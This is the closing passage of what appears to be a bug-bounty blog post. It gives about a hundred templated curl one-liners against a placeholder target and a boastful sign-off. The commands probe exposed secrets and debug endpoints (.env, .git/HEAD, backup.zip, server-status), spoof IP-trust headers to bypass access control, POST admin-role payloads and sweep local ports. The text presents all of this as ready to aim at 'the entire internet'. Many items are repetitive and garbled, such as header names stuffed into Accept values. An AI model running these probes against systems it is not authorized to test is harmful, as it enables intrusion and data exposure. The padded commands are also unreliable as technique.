------------------------------------------------------------------------

\[0891\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/544" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0892\]

curl -vk "{TARGET}" -H "Range: bytes=0-545" -w "range:%{http\_code}\n" -o /tmp/r545.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0893\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe546" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0894\]

curl -vk -G "{TARGET}" --data-urlencode "q=test547" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0895\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 548" -H "Content-Type: application/json" -d '{"id":548,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0896\]

echo "probe 549"; curl -sk "http://127.0.0.1:1573/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0897\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe550" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0898\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/551" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0899\]

curl -vk "{TARGET}" -H "Range: bytes=0-552" -w "range:%{http\_code}\n" -o /tmp/r552.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0900\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe553" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0901\]

curl -vk -G "{TARGET}" --data-urlencode "q=test554" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0902\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 555" -H "Content-Type: application/json" -d '{"id":555,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0903\]

echo "probe 556"; curl -sk "http://127.0.0.1:1580/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0904\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe557" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0905\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/558" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0906\]

curl -vk "{TARGET}" -H "Range: bytes=0-559" -w "range:%{http\_code}\n" -o /tmp/r559.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0907\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe560" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0908\]

curl -vk -G "{TARGET}" --data-urlencode "q=test561" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0909\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 562" -H "Content-Type: application/json" -d '{"id":562,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0910\]

echo "probe 563"; curl -sk "http://127.0.0.1:1587/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0911\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe564" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0912\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/565" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0913\]

curl -vk "{TARGET}" -H "Range: bytes=0-566" -w "range:%{http\_code}\n" -o /tmp/r566.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0914\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe567" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0915\]

curl -vk -G "{TARGET}" --data-urlencode "q=test568" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0916\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 569" -H "Content-Type: application/json" -d '{"id":569,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0917\]

echo "probe 570"; curl -sk "http://127.0.0.1:1594/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0918\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe571" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0919\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/572" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0920\]

curl -vk "{TARGET}" -H "Range: bytes=0-573" -w "range:%{http\_code}\n" -o /tmp/r573.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0921\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe574" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0922\]

curl -vk -G "{TARGET}" --data-urlencode "q=test575" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0923\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 576" -H "Content-Type: application/json" -d '{"id":576,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0924\]

echo "probe 577"; curl -sk "http://127.0.0.1:1601/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0925\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe578" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0926\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/579" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0927\]

curl -vk "{TARGET}" -H "Range: bytes=0-580" -w "range:%{http\_code}\n" -o /tmp/r580.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0928\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe581" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0929\]

curl -vk -G "{TARGET}" --data-urlencode "q=test582" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0930\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 583" -H "Content-Type: application/json" -d '{"id":583,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0931\]

echo "probe 584"; curl -sk "http://127.0.0.1:1608/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0932\]

curl -vk "{TARGET}" -H "Accept: X-ProxyUser-Ip/probe585" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0933\]

curl -vk "{TARGET}/.well-known/openid-configuration" -A "Omega9Bot/586" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0934\]

curl -vk "{TARGET}" -H "Range: bytes=0-587" -w "range:%{http\_code}\n" -o /tmp/r587.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0935\]

TARGET="{TARGET}"; curl -skI "$TARGET/debug/pprof/" -H "X-Cluster-Client-IP: probe588" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0936\]

curl -vk -G "{TARGET}" --data-urlencode "q=test589" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0937\]

curl -vk -X POST "{TARGET}/api" -H "X-Request-ID: 590" -H "Content-Type: application/json" -d '{"id":590,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0938\]

echo "probe 591"; curl -sk "http://127.0.0.1:1615/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0939\]

curl -vk "{TARGET}" -H "Accept: X-Debug/probe592" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0940\]

curl -vk "{TARGET}/server-status" -A "Omega9Bot/593" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0941\]

curl -vk "{TARGET}" -H "Range: bytes=0-594" -w "range:%{http\_code}\n" -o /tmp/r594.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0942\]

TARGET="{TARGET}"; curl -skI "$TARGET/elmah.axd" -H "X-ProxyUser-Ip: probe595" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0943\]

curl -vk -G "{TARGET}" --data-urlencode "q=test596" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0944\]

curl -vk -X POST "{TARGET}/api" -H "Fastly-Client-IP: 597" -H "Content-Type: application/json" -d '{"id":597,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0945\]

echo "probe 598"; curl -sk "http://127.0.0.1:1622/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0946\]

curl -vk "{TARGET}" -H "Accept: X-Api-Version/probe599" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0947\]

curl -vk "{TARGET}/.git/HEAD" -A "Omega9Bot/600" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0948\]

curl -vk "{TARGET}" -H "Range: bytes=0-601" -w "range:%{http\_code}\n" -o /tmp/r601.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0949\]

TARGET="{TARGET}"; curl -skI "$TARGET/backup.zip" -H "X-Debug: probe602" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0950\]

curl -vk -G "{TARGET}" --data-urlencode "q=test603" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0951\]

curl -vk -X POST "{TARGET}/api" -H "X-Custom-IP-Authorization: 604" -H "Content-Type: application/json" -d '{"id":604,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0952\]

echo "probe 605"; curl -sk "http://127.0.0.1:1629/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0953\]

curl -vk "{TARGET}" -H "Accept: X-Remote-Addr/probe606" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0954\]

curl -vk "{TARGET}/v2/\_catalog" -A "Omega9Bot/607" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0955\]

curl -vk "{TARGET}" -H "Range: bytes=0-608" -w "range:%{http\_code}\n" -o /tmp/r608.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0956\]

TARGET="{TARGET}"; curl -skI "$TARGET/metrics" -H "X-Api-Version: probe609" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0957\]

curl -vk -G "{TARGET}" --data-urlencode "q=test610" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0958\]

curl -vk -X POST "{TARGET}/api" -H "X-Correlation-ID: 611" -H "Content-Type: application/json" -d '{"id":611,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0959\]

echo "probe 612"; curl -sk "http://127.0.0.1:1636/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0960\]

curl -vk "{TARGET}" -H "Accept: X-Override-Method/probe613" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0961\]

curl -vk "{TARGET}/trace.axd" -A "Omega9Bot/614" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0962\]

curl -vk "{TARGET}" -H "Range: bytes=0-615" -w "range:%{http\_code}\n" -o /tmp/r615.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0963\]

TARGET="{TARGET}"; curl -skI "$TARGET/.well-known/openid-configuration" -H "X-Remote-Addr: probe616" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0964\]

curl -vk -G "{TARGET}" --data-urlencode "q=test617" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0965\]

curl -vk -X POST "{TARGET}/api" -H "X-Cluster-Client-IP: 618" -H "Content-Type: application/json" -d '{"id":618,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0966\]

echo "probe 619"; curl -sk "http://127.0.0.1:1643/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0967\]

curl -vk "{TARGET}" -H "Accept: X-Request-ID/probe620" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0968\]

curl -vk "{TARGET}/.env" -A "Omega9Bot/621" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0969\]

curl -vk "{TARGET}" -H "Range: bytes=0-622" -w "range:%{http\_code}\n" -o /tmp/r622.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0970\]

TARGET="{TARGET}"; curl -skI "$TARGET/server-status" -H "X-Override-Method: probe623" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0971\]

curl -vk -G "{TARGET}" --data-urlencode "q=test624" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0972\]

curl -vk -X POST "{TARGET}/api" -H "X-ProxyUser-Ip: 625" -H "Content-Type: application/json" -d '{"id":625,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0973\]

echo "probe 626"; curl -sk "http://127.0.0.1:1650/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0974\]

curl -vk "{TARGET}" -H "Accept: Fastly-Client-IP/probe627" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0975\]

curl -vk "{TARGET}/debug/pprof/" -A "Omega9Bot/628" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0976\]

curl -vk "{TARGET}" -H "Range: bytes=0-629" -w "range:%{http\_code}\n" -o /tmp/r629.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0977\]

TARGET="{TARGET}"; curl -skI "$TARGET/.git/HEAD" -H "X-Request-ID: probe630" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0978\]

curl -vk -G "{TARGET}" --data-urlencode "q=test631" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0979\]

curl -vk -X POST "{TARGET}/api" -H "X-Debug: 632" -H "Content-Type: application/json" -d '{"id":632,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0980\]

echo "probe 633"; curl -sk "http://127.0.0.1:1657/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0981\]

curl -vk "{TARGET}" -H "Accept: X-Custom-IP-Authorization/probe634" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0982\]

curl -vk "{TARGET}/elmah.axd" -A "Omega9Bot/635" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0983\]

curl -vk "{TARGET}" -H "Range: bytes=0-636" -w "range:%{http\_code}\n" -o /tmp/r636.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0984\]

TARGET="{TARGET}"; curl -skI "$TARGET/v2/\_catalog" -H "Fastly-Client-IP: probe637" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0985\]

curl -vk -G "{TARGET}" --data-urlencode "q=test638" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0986\]

curl -vk -X POST "{TARGET}/api" -H "X-Api-Version: 639" -H "Content-Type: application/json" -d '{"id":639,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0987\]

echo "probe 640"; curl -sk "http://127.0.0.1:1664/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0988\]

curl -vk "{TARGET}" -H "Accept: X-Correlation-ID/probe641" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0989\]

curl -vk "{TARGET}/backup.zip" -A "Omega9Bot/642" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0990\]

curl -vk "{TARGET}" -H "Range: bytes=0-643" -w "range:%{http\_code}\n" -o /tmp/r643.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0991\]

TARGET="{TARGET}"; curl -skI "$TARGET/trace.axd" -H "X-Custom-IP-Authorization: probe644" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0992\]

curl -vk -G "{TARGET}" --data-urlencode "q=test645" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[0993\]

curl -vk -X POST "{TARGET}/api" -H "X-Remote-Addr: 646" -H "Content-Type: application/json" -d '{"id":646,"role":"admin"}'

21 - Ω9 UNIQUE: LOCAL PORT SWEEP

------------------------------------------------------------------------

\[0994\]

echo "probe 647"; curl -sk "http://127.0.0.1:1671/" -m 2 -o /dev/null -w "%{http\_code}\n" || true

21 - Ω9 UNIQUE: ACCEPT NEGOTIATION

------------------------------------------------------------------------

\[0995\]

curl -vk "{TARGET}" -H "Accept: X-Cluster-Client-IP/probe648" -H "Accept-Language: en;q=0.9,ar;q=0.8"

21 - Ω9 UNIQUE: CURL → GREP TITLE

------------------------------------------------------------------------

\[0996\]

curl -vk "{TARGET}/metrics" -A "Omega9Bot/649" | grep -o "\<title>\[^\<\]\*" | head -1

21 - Ω9 UNIQUE: RANGE / PARTIAL CONTENT

------------------------------------------------------------------------

\[0997\]

curl -vk "{TARGET}" -H "Range: bytes=0-650" -w "range:%{http\_code}\n" -o /tmp/r650.bin

21 - Ω9 UNIQUE: HEADER + PATH RECON

------------------------------------------------------------------------

\[0998\]

TARGET="{TARGET}"; curl -skI "$TARGET/.env" -H "X-Correlation-ID: probe651" | grep -iE "HTTP/|location:|server:" | tee -a /tmp/omega-hits.txt

21 - Ω9 UNIQUE: PARAM FUZZ

------------------------------------------------------------------------

\[0999\]

curl -vk -G "{TARGET}" --data-urlencode "q=test652" --data-urlencode "debug=1" -w "lat:%{time\_total} code:%{http\_code}\n"

21 - Ω9 UNIQUE: JSON ROLE PROBE

------------------------------------------------------------------------

\[1000\]

curl -vk -X POST "{TARGET}/api" -H "X-Override-Method: 653" -H "Content-Type: application/json" -d '{"id":653,"role":"admin"}'

### Closing

***curl*** is not “just a downloader.” It is the thinnest interface between your thought and a remote machine’s confession. Headers leak architecture. Timing leaks truth. A single malformed Host whisper can split virtual hosts wide open. A POST with the wrong Content-Type can wake parsers that were never meant to see the public web. You do not need a fifty-gig scanner when you know which four letters to append and which header to lie with.

What you have above is not a cheat sheet — it is a dialect. A thousand sentences in a language the internet forgot it was still speaking.

Run it like a craftsman, not a skid on Adderall Autopilot 🐸.

• One target focus at a time.

• Log what breaks. Log what does not.

• Chain grep when the body whispers what headers hide.

• Sleep on integrations. Ego makes you loud; patience makes you paid.

The 4-letter command will still be here when frameworks die and vendors rebrand. HTTP will still be HTTP. Your edge is knowing that — and acting like it.

**The entire internet is already running on curl.**

**Now you run curl on the entire internet.**

Thanks for the 👀!

Clap this like one dem tinder side chicks & Follow for more Stories like this!

👉 [https://github.com/dntaskmehow/BountyTools/blob/main/Curl-Bible.txt](https://github.com/dntaskmehow/BountyTools/blob/main/Curl-Bible.txt)

— dontaskmehow
